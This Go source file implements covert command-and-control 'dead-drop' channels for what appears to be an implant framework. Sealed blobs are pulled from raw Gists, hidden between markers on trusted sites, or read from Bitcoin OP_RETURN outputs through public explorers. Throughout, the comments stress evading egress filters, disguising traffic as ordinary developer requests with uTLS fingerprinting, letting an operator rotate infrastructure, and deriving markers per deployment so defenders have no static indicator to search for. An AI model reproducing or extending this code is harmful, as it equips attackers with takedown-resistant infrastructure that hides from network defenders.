package discovery

import (
	"context"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"net/http"
	"regexp"
	"strings"
	"time"

	"internal/sync-mesh/pkg/keyderiv"
)

// The providers below round out the blueprint's dead-drop cascade with three
// covert retrieval channels: a raw Gist/snippet, a blob embedded in an on-chain
// OP_RETURN (read via a public explorer), and a blob stashed in a high-reputation
// "living-off-trusted-sites" page. All three share the uTLS-fingerprinted fetch
// path (blueprint Module F); each documents its honest rest-gaps.

// ── Gist ─────────────────────────────────────────────────────────────────────

// GistDrop fetches a raw GitHub/GitLab Gist (or snippet) whose body contains one
// base64-encoded sealed blob per line — retrieval looks like ordinary developer
// traffic to a trusted host. Pointing at the *raw* revision URL means a GET
// always returns the latest content, so the operator rotates infra by editing
// the gist in place; no code change or redeploy is needed.
//
// Rest-gap: this reads the raw URL as given; it does not walk the gist's
// revision history or resolve a "latest" alias from the gist API. Point it at a
// raw URL that tracks HEAD (e.g. .../raw/<file>, without a commit SHA).
type GistDrop struct {
	RawURL string
	client *http.Client
}

// NewGistDrop builds a GistDrop over the shared (uTLS for https) fetch path.
func NewGistDrop(rawURL string) *GistDrop {
	return &GistDrop{RawURL: rawURL, client: httpClientForURL(rawURL, 20*time.Second)}
}

func (g *GistDrop) Name() string { return "gist:" + g.RawURL }

func (g *GistDrop) Fetch(ctx context.Context) ([][]byte, error) {
	body, err := fetchBody(ctx, g.client, "gist drop", g.RawURL)
	if err != nil {
		return nil, err
	}
	blobs := decodeBase64Blobs(strings.TrimSpace(body))
	if len(blobs) == 0 {
		return nil, fmt.Errorf("gist drop %s: no valid blobs", g.RawURL)
	}
	return blobs, nil
}

// ── Living-off-Trusted-Sites ────────────────────────────────────────────────

// lotsDelims bracket a sealed blob embedded anywhere inside an otherwise
// innocuous page (a comment body, a profile "bio", a spreadsheet cell). Egress
// filters see only an allow-listed destination; the blob hides in the noise.
//
// These static values are the no-PSK fallback only. With a PSK the markers are
// PSK-derived per deployment (see lotsMarkersFor), so the fixed "[rd]" literal —
// a static, cross-deployment IOC a defender could grep trusted-site content for
// — is not exposed. The SaaS channel in pkg/lots derives with the SAME label
// (lotsMarkerLabel) so a deployment's marker footprint is identical everywhere.
const (
	lotsOpen  = "[rd]"
	lotsClose = "[/rd]"
)

// lotsMarkerLabel MUST match pkg/lots.lotsMarkerLabel so both packages derive an
// identical per-deployment marker from the shared PSK.
const lotsMarkerLabel = "lots-marker"

// lotsMarkerRegexp builds the extraction pattern for a marker pair.
func lotsMarkerRegexp(open, close string) *regexp.Regexp {
	return regexp.MustCompile(regexp.QuoteMeta(open) + `([A-Za-z0-9+/=\s]+?)` + regexp.QuoteMeta(close))
}

var lotsPattern = lotsMarkerRegexp(lotsOpen, lotsClose)

// lotsMarkersFor returns the marker pair and pattern for the given PSK: derived
// (keyderiv.Marker) when a PSK is set, otherwise the static fallback markers.
func lotsMarkersFor(psk string) (open, close string, pat *regexp.Regexp) {
	if psk == "" {
		return lotsOpen, lotsClose, lotsPattern
	}
	open, close = keyderiv.Marker(psk, lotsMarkerLabel)
	return open, close, lotsMarkerRegexp(open, close)
}

// LoTSWrap wraps a base64 dead-drop blob in the LoTS markers an operator must
// place on a trusted site for --deaddrop-lots retrieval. The markers are
// PSK-derived (same as the fetch side) so the placed footprint carries no static
// [rd] literal. Exposed for the controller's deaddrop-encode helper.
func LoTSWrap(psk, blob string) string {
	open, close, _ := lotsMarkersFor(psk)
	return open + blob + close
}

// LoTSDrop (Living-off-Trusted-Sites) extracts a sealed blob wrapped in [rd]…
// [/rd] markers from a high-reputation service's page (a paste site, a docs
// platform, a public profile field). Unlike HTTPDrop — which expects a bare
// body of base64 lines — LoTSDrop tolerates surrounding prose/HTML, so the blob
// can be tucked into a comment or description among normal content.
//
// Rest-gap: extraction is marker-based, not site-schema-aware; it does not log
// into or drive a specific site's API. The operator is responsible for placing
// the [rd]…[/rd]-wrapped blob where an unauthenticated GET of Ref returns it.
type LoTSDrop struct {
	// Site is a human label for the channel (e.g. "pastebin"); it does not
	// affect fetching and is only surfaced in Name()/logs.
	Site string
	// Ref is the fully-qualified URL whose response embeds the marked blob.
	Ref     string
	open    string
	close   string
	pattern *regexp.Regexp
	client  *http.Client
}

// NewLoTSDrop builds a LoTSDrop. site is a free-form label; ref is the URL to
// GET; psk selects the marker (PSK-derived when set, static "[rd]" fallback when
// empty). The operator must place the blob wrapped in the matching marker — see
// LoTSWrap / the controller's deaddrop-encode output.
func NewLoTSDrop(site, ref, psk string) *LoTSDrop {
	open, close, pat := lotsMarkersFor(psk)
	return &LoTSDrop{Site: site, Ref: ref, open: open, close: close, pattern: pat, client: httpClientForURL(ref, 20*time.Second)}
}

func (l *LoTSDrop) Name() string {
	if l.Site != "" {
		return "lots:" + l.Site + ":" + l.Ref
	}
	return "lots:" + l.Ref
}

func (l *LoTSDrop) Fetch(ctx context.Context) ([][]byte, error) {
	body, err := fetchBody(ctx, l.client, "lots drop", l.Ref)
	if err != nil {
		return nil, err
	}
	var blobs [][]byte
	for _, m := range l.pattern.FindAllStringSubmatch(body, -1) {
		// Strip whitespace the operator (or the host's rendering) may have
		// injected inside the markers before base64-decoding.
		tok := strings.Join(strings.Fields(m[1]), "")
		if raw, err := base64.StdEncoding.DecodeString(tok); err == nil && len(raw) > 0 {
			blobs = append(blobs, raw)
		}
	}
	if len(blobs) == 0 {
		return nil, fmt.Errorf("lots drop %s: no %s…%s blob found", l.Ref, l.open, l.close)
	}
	return blobs, nil
}

// ── Blockchain (OP_RETURN via public explorer) ──────────────────────────────

// hexToken matches long hex runs in an explorer response. A sealed blob is at
// least dropNonceSize+secretbox.Overhead = 40 bytes = 80 hex chars, so we only
// consider runs that could plausibly carry one (raw) or an OP_RETURN wrapping.
var hexToken = regexp.MustCompile(`[0-9a-fA-F]{72,}`)

// BlockchainDrop reads a sealed blob embedded in an on-chain OP_RETURN output,
// fetched through a public chain-explorer endpoint (censorship-resistant and
// hard to take down). ExplorerURL is any URL whose response body contains the
// output script(s) as hex — most explorers expose a raw-tx or scriptPubKey hex
// field in their JSON. Every long hex run is examined: OP_RETURN scripts
// (opcode 0x6a) have their pushed data extracted; other runs are hex-decoded
// as-is. Each recovered payload is returned as a candidate sealed blob.
//
// Rest-gaps: (1) retrieval trusts a third-party explorer over HTTPS — there is
// no direct P2P chain sync or Merkle-proof validation, and the explorer sees
// the query. (2) A standard OP_RETURN carries ~80 bytes; a blob larger than
// that must be split across multiple outputs/txs, which this reader returns as
// separate candidates without cross-tx ordering — prefer the HTTP/Gist channel
// for large peer sets. (3) ENS-TXT / contract-storage variants are not parsed.
type BlockchainDrop struct {
	Chain       string // human label (e.g. "btc"); surfaced in Name()/logs only
	Address     string // human label for the watched address/tx; not fetched directly
	ExplorerURL string // URL returning the tx/output script hex
	client      *http.Client
}

// NewBlockchainDrop builds a BlockchainDrop. chain/address are labels; explorerURL
// is the endpoint actually fetched.
func NewBlockchainDrop(chain, address, explorerURL string) *BlockchainDrop {
	return &BlockchainDrop{
		Chain:       chain,
		Address:     address,
		ExplorerURL: explorerURL,
		client:      httpClientForURL(explorerURL, 20*time.Second),
	}
}

func (b *BlockchainDrop) Name() string {
	return "chain:" + b.Chain + ":" + b.Address
}

func (b *BlockchainDrop) Fetch(ctx context.Context) ([][]byte, error) {
	body, err := fetchBody(ctx, b.client, "chain drop", b.ExplorerURL)
	if err != nil {
		return nil, err
	}
	var blobs [][]byte
	for _, tokHex := range hexToken.FindAllString(body, -1) {
		raw, err := hex.DecodeString(tokHex)
		if err != nil {
			continue // odd length or non-hex neighbours
		}
		if data, ok := parseOpReturn(raw); ok {
			blobs = append(blobs, data)
			continue
		}
		blobs = append(blobs, raw)
	}
	if len(blobs) == 0 {
		return nil, fmt.Errorf("chain drop %s: no embedded payload found", b.ExplorerURL)
	}
	return blobs, nil
}

// parseOpReturn extracts the data pushed by an OP_RETURN script. It expects the
// script to start with 0x6a (OP_RETURN) followed by a single push: a direct
// length byte (<0x4c), or OP_PUSHDATA1/2/4 (0x4c/0x4d/0x4e) with a little-endian
// length. Returns (data, true) on a well-formed single-push OP_RETURN.
func parseOpReturn(script []byte) ([]byte, bool) {
	if len(script) < 2 || script[0] != 0x6a {
		return nil, false
	}
	i := 1
	op := script[i]
	i++
	var n int
	switch {
	case op < 0x4c:
		n = int(op)
	case op == 0x4c: // OP_PUSHDATA1
		if i >= len(script) {
			return nil, false
		}
		n = int(script[i])
		i++
	case op == 0x4d: // OP_PUSHDATA2 (LE)
		if i+2 > len(script) {
			return nil, false
		}
		n = int(script[i]) | int(script[i+1])<<8
		i += 2
	case op == 0x4e: // OP_PUSHDATA4 (LE)
		if i+4 > len(script) {
			return nil, false
		}
		n = int(script[i]) | int(script[i+1])<<8 | int(script[i+2])<<16 | int(script[i+3])<<24
		i += 4
	default:
		return nil, false
	}
	if n <= 0 || i+n != len(script) {
		return nil, false
	}
	return script[i : i+n], true
}
